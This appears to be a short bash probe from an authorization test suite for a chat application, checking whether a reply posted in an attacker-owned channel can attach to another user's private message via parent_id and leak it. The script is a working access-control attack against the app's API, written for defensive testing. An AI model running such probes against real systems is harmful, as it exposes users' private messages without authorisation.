#!/usr/bin/env bash
# Attack: hang a reply under someone else's private message.
#
# A reply names its parent with parent_id. The app should require the parent to
# be in the same channel the reply is posted to. If it does not, the outsider
# can post a reply in a channel it owns, pointing at a private message. The
# response, the outsider's own message list, or the parent's reply list may then
# include the parent or its other replies.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
slug="rt-$(date +%s | tail -c 7)$RANDOM"
own=$(api "$t" POST /api/workspaces "{\"slug\":\"$slug\",\"name\":\"x\"}" | harvest channel | head -1)
[ -z "$own" ] && exit 0
for m in $(message_ids "$t"); do
  r=$(api "$t" POST "/api/channels/$own/messages" "{\"body\":\"re\",\"parent_id\":$(jid "$m")}")
  printf '%s\n' "$r"
  case "$r" in *'"message"'*) api "$t" GET "/api/messages/$m/replies?limit=200"; api "$t" GET "/api/messages/$m";; esac
done | flags
pages "$t" "/api/channels/$own/messages" | flags
